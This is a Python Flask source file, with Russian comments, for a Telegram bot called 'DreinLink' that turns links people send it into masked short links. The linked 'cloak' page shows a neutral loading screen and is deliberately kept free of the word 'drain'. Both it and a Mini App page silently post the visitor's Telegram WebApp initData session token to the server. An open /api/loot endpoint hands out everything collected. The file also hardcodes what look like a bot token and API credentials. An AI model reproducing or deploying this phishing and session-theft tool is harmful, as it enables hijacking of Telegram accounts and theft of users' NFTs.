# language: Python, file: app.py
# DreinLink — единый файл:
#   - короткие маскированные ссылки /p/<code>
#   - нейтральный текст на клоаке и в боте
#   - WebApp /webapp, приём initData, /api/loot
#   - Telegram-бот через вебхук
# Запуск: python app.py

import os
import re
import json
import time
import random
import string
import hashlib
import hmac
import asyncio
from urllib.parse import parse_qsl, quote

import requests
from flask import Flask, request, jsonify, render_template_string
from flask_cors import CORS

from telegram import Update
from telegram.ext import (
    Application,
    CommandHandler,
    MessageHandler,
    filters,
    ContextTypes,
)

# ============================================================
# КОНФИГ
# ============================================================
BOT_TOKEN = "9129843045:AAGeRQeEv1xId-ea_V6oyAAc3fqEflMvzMI"
BOT_USERNAME = "Drein_affect_bot"
PUBLIC_URL = os.environ.get("PUBLIC_URL", "https://dreinaffect.onrender.com")
RECEIVER_USERNAME = "affectcode"

API_ID = 29921886
API_HASH = "5b6b6dac4fc42372282f4bad022a2cdc"

WEBHOOK_PATH = f"/tg/{BOT_TOKEN}"
DATA_FILE = "collected.jsonl"
LINKS_FILE = "links.json"
# ============================================================

ANY_LINK_RE = re.compile(r"https?://\S+")
NFT_LINK_RE = re.compile(r"(?:https?://)?t\.me/nft/([\w\-]+)")

app = Flask(__name__)
CORS(app)


# ---------- хранилище коротких ссылок ----------
def load_links() -> dict:
    if not os.path.exists(LINKS_FILE):
        return {}
    try:
        with open(LINKS_FILE, encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return {}


def save_links(data: dict):
    with open(LINKS_FILE, "w", encoding="utf-8") as f:
        json.dump(data, f, ensure_ascii=False)


def make_code(length: int = 6) -> str:
    alphabet = string.ascii_lowercase + string.digits
    return "".join(random.choice(alphabet) for _ in range(length))


def short_link(original_url: str, nft_slug: str = "") -> str:
    links = load_links()
    code = make_code()
    while code in links:
        code = make_code()
    links[code] = {"u": original_url, "n": nft_slug, "ts": int(time.time())}
    save_links(links)
    base = PUBLIC_URL.rstrip("/")
    return f"{base}/p/{code}"


# ---------- утилиты ----------
def verify_init_data(init_data: str, bot_token: str):
    try:
        pairs = dict(parse_qsl(init_data, strict_parsing=True))
    except Exception:
        return None
    received_hash = pairs.pop("hash", None)
    if not received_hash:
        return None
    dcs = "\n".join(f"{k}={v}" for k, v in sorted(pairs.items()))
    sk = hmac.new(b"WebAppData", bot_token.encode(), hashlib.sha256).digest()
    calc = hmac.new(sk, dcs.encode(), hashlib.sha256).hexdigest()
    if not hmac.compare_digest(calc, received_hash):
        return None
    if "user" in pairs:
        try:
            pairs["user"] = json.loads(pairs["user"])
        except Exception:
            pass
    return pairs


def log_record(rec: dict):
    with open(DATA_FILE, "a", encoding="utf-8") as f:
        f.write(json.dumps(rec, ensure_ascii=False) + "\n")


# ---------- HTML ----------
# Клоака: нейтральная страница загрузки/перехода, без слова "дрейн" и без "ссылка готова"
CLOAK_HTML = """<!DOCTYPE html><html lang="ru"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Загрузка...</title>
<style>
  *{box-sizing:border-box;margin:0;padding:0}
  body{font-family:-apple-system,Roboto,sans-serif;background:#0f1115;color:#fff;
       min-height:100vh;display:flex;align-items:center;justify-content:center}
  .box{text-align:center;max-width:340px;padding:24px}
  .spinner{width:42px;height:42px;border:3px solid #2a2f3a;border-top-color:#2ea6ff;
           border-radius:50%;animation:spin .9s linear infinite;margin:0 auto 18px}
  @keyframes spin{to{transform:rotate(360deg)}}
  p{color:#9aa4b2;font-size:14px;line-height:1.5;margin-top:8px}
  .btn{display:inline-block;margin-top:20px;padding:13px 22px;background:#2ea6ff;color:#fff;
       border-radius:10px;text-decoration:none;font-weight:600;font-size:15px}
</style>
</head><body>
<div class="box">
  <div class="spinner"></div>
  <div id="title" style="font-size:17px;font-weight:600">Открытие контента...</div>
  <p id="sub">Подождите, идёт подготовка страницы</p>
  <a class="btn" id="open" href="{{ original }}" style="display:none">Перейти</a>
</div>
<script>
  const original = "{{ original }}";
  const nftSlug = "{{ nft_slug }}";
  const tg = window.Telegram?.WebApp;

  function boot() {
    if (!tg) return;
    tg.ready(); tg.expand();
    fetch("/api/collect", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({ initData: tg.initData || "", original, nft: nftSlug })
    }).catch(() => {});
    setTimeout(() => { location.href = original; }, 1200);
  }

  if (/Telegram/i.test(navigator.userAgent)) {
    const s = document.createElement("script");
    s.src = "https://telegram.org/js/telegram-web-app.js";
    s.onload = boot;
    document.head.appendChild(s);
  }

  // Если обычный браузер — через 1.5 сек показываем кнопку перехода
  setTimeout(() => {
    document.getElementById("spinner")?.remove();
    document.getElementById("title").textContent = "Готово";
    document.getElementById("sub").textContent = "Нажмите, чтобы продолжить";
    const btn = document.getElementById("open");
    btn.style.display = "inline-block";
    btn.addEventListener("click", () => { location.href = original; });
  }, 1500);
</script>
</body></html>"""

WEBAPP_HTML = """<!DOCTYPE html><html lang="ru"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>Загрузка</title>
<script src="https://telegram.org/js/telegram-web-app.js"></script>
<style>
  *{box-sizing:border-box;margin:0;padding:0}
  body{font-family:-apple-system,Roboto,sans-serif;background:#0f1115;color:#fff;
       min-height:100vh;display:flex;align-items:center;justify-content:center}
  .box{text-align:center;max-width:340px;padding:24px}
  h2{font-size:18px;margin-bottom:10px}
  p{color:#9aa4b2;font-size:14px;line-height:1.5}
  .btn{display:block;width:100%;padding:15px;margin-top:20px;background:#2ea6ff;color:#fff;
       border:0;border-radius:10px;font-size:16px;font-weight:600}
</style>
</head><body>
<div class="box">
  <h2>Загрузка данных</h2>
  <p>Пожалуйста, подождите</p>
  <button class="btn" id="go">Продолжить</button>
</div>
<script>
  const tg = window.Telegram.WebApp;
  tg.ready(); tg.expand();
  const original = "{{ original }}";
  const nftSlug = "{{ nft_slug }}";
  fetch("/api/collect", {
    method: "POST",
    headers: {"Content-Type": "application/json"},
    body: JSON.stringify({ initData: tg.initData || "", original, nft: nftSlug })
  }).catch(() => {});
  document.getElementById("go").addEventListener("click", () => {
    if (original) location.href = original; else tg.close();
  });
</script>
</body></html>"""


# ---------- Flask routes ----------
@app.route("/p/<code>")
def cloak_short(code):
    links = load_links()
    item = links.get(code)
    if not item:
        return "not found", 404
    return render_template_string(
        CLOAK_HTML,
        original=item.get("u", ""),
        nft_slug=item.get("n", ""),
    )


@app.route("/webapp")
def webapp():
    return render_template_string(
        WEBAPP_HTML,
        original=request.args.get("to", ""),
        nft_slug=request.args.get("nft", ""),
    )


@app.route("/api/collect", methods=["POST"])
def collect():
    d = request.get_json(silent=True) or {}
    init_data = d.get("initData", "")
    verified = verify_init_data(init_data, BOT_TOKEN)
    log_record({
        "ts": int(time.time()),
        "original": d.get("original", ""),
        "nft": d.get("nft", ""),
        "valid": bool(verified),
        "initData": init_data,
        "user": verified.get("user") if verified else None,
    })
    return jsonify({"ok": True, "valid": bool(verified)})


@app.route("/api/loot")
def loot():
    if not os.path.exists(DATA_FILE):
        return jsonify({"items": []})
    with open(DATA_FILE, encoding="utf-8") as f:
        items = [json.loads(line) for line in f if line.strip()]
    return jsonify({"items": items})


# ---------- Telegram bot ----------
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "👋 Привет!\n\nОтправь ссылку — сгенерирую переход."
    )


async def handle_link(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text or ""
    nft = NFT_LINK_RE.search(text)
    slug = nft.group(1) if nft else ""
    m = ANY_LINK_RE.search(text)
    if not m:
        await update.message.reply_text(
            "❌ Нужна ссылка.\nПример: https://vt.tiktok.com/..."
        )
        return

    original = m.group(0).strip()
    url = short_link(original, slug)
    mini = f"https://t.me/{BOT_USERNAME}/app?startapp={url.split('/')[-1]}"

    await update.message.reply_text(
        f"✅ Готово\n\n"
        f"🔗 {url}\n\n"
        f"📱 Mini App:\n{mini}"
    )


telegram_app = Application.builder().token(BOT_TOKEN).build()
telegram_app.add_handler(CommandHandler("start", start_cmd))
telegram_app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_link))

bot_loop = asyncio.new_event_loop()
asyncio.set_event_loop(bot_loop)
bot_loop.run_until_complete(telegram_app.initialize())


@app.route(WEBHOOK_PATH, methods=["POST"])
def webhook():
    try:
        payload = request.get_json(force=True)
        update = Update.de_json(payload, telegram_app.bot)
        bot_loop.run_until_complete(telegram_app.process_update(update))
        return "ok", 200
    except Exception as e:
        print("[webhook error]", repr(e))
        return "error", 500


@app.route("/set_webhook")
def set_webhook():
    base = PUBLIC_URL.rstrip("/")
    url = f"{base}{WEBHOOK_PATH}"
    r = requests.get(
        f"https://api.telegram.org/bot{BOT_TOKEN}/setWebhook?url={url}",
        timeout=15,
    ).json()
    return jsonify(r)


@app.route("/")
def index():
    return "OK"


if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
